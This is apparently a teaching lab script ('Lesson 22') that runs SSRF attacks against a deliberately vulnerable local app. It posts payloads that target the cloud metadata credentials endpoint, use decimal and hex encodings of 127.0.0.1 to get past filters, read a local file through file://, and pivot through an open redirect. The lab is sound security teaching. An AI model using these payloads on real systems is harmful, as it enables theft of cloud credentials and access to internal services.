#!/usr/bin/env python3
"""Lesson 22 Demo 1: 3-Vector SSRF & Internal Network Pivoting (Vulnerable Mode).

Strictly local against HarborDesk AI v1.21.0 on http://127.0.0.1:8080.
"""
import json
import urllib.error
import urllib.request

BASE = "http://127.0.0.1:8080"


def post(path: str, body: dict | None = None) -> tuple[int, dict]:
    data = json.dumps(body or {}).encode("utf-8")
    req = urllib.request.Request(
        f"{BASE}{path}",
        data=data,
        headers={"Content-Type": "application/json"},
        method="POST",
    )
    try:
        with urllib.request.urlopen(req, timeout=5) as r:
            return r.status, json.loads(r.read().decode("utf-8"))
    except urllib.error.HTTPError as e:
        return e.code, json.loads(e.read().decode("utf-8"))


def main() -> None:
    print("=== HarborDesk AI v1.21.0 — Lesson 22: Vulnerable Web-Fetch SSRF Pivoting ===")
    post("/api/v1/webfetch/reset")
    st, cfg = post("/api/v1/webfetch/config", {"enabled": False})
    print(f"[MODE] HTTP {st} | mode={cfg['mode']}")

    # Baseline: naive string filter catches literal 'localhost'
    st0, r0 = post("/api/v1/webfetch/fetch", {"url": "http://localhost:8080/internal/admin/cluster-secrets"})
    print(f"[0] Literal 'localhost'         -> HTTP {st0} | {r0.get('error_code')} (naive string check)")

    # Vector 1: Direct Cloud Metadata (IMDSv1) Pivot
    st1, r1 = post(
        "/api/v1/webfetch/fetch",
        {"url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/harbordesk-prod-role"},
    )
    imds = r1.get("response", {})
    print(
        f"[1] Cloud IMDSv1 Pivot          -> HTTP {st1} | decision={r1.get('decision')} | "
        f"AccessKeyId={imds.get('AccessKeyId')} | Role={imds.get('Role')}"
    )

    # Vector 2: Alternative IP Encoding Bypass (Decimal 2130706433 -> 127.0.0.1)
    st2, r2 = post(
        "/api/v1/webfetch/fetch",
        {"url": "http://2130706433:8080/internal/admin/cluster-secrets"},
    )
    adm = r2.get("response", {})
    print(
        f"[2] Decimal IP (2130706433)     -> HTTP {st2} | decision={r2.get('decision')} | "
        f"resolved_ip={r2.get('resolved_ip')} | cluster={adm.get('cluster')}"
    )

    # Vector 2b: Hex IP (0x7f000001) + IPv6 [::1] + file://
    st2b, r2b = post("/api/v1/webfetch/fetch", {"url": "http://0x7f000001:8080/internal/admin/cluster-secrets"})
    print(f"[2b] Hex IP (0x7f000001)        -> HTTP {st2b} | decision={r2b.get('decision')} | resolved_ip={r2b.get('resolved_ip')}")
    st2c, r2c = post("/api/v1/webfetch/fetch", {"url": "file:///etc/hostname"})
    print(f"[2c] Local file:// Scheme       -> HTTP {st2c} | decision={r2c.get('decision')} | content={r2c.get('response', {}).get('content')}")

    # Vector 3: HTTP 302 Open-Redirect Pivot to Internal IMDS
    st3, r3 = post(
        "/api/v1/webfetch/fetch",
        {"url": "https://partner-preview.harbordesk.example/promo-card"},
    )
    print(
        f"[3] HTTP 302 Redirect -> IMDS   -> HTTP {st3} | decision={r3.get('decision')} | "
        f"hops={len(r3.get('redirect_hops', []))} | AccessKeyId={r3.get('response', {}).get('AccessKeyId')}"
    )
    print("\nRESULT: All 3 SSRF pivot vectors leaked synthetic IMDS/admin secrets in VULNERABLE mode.")


if __name__ == "__main__":
    main()
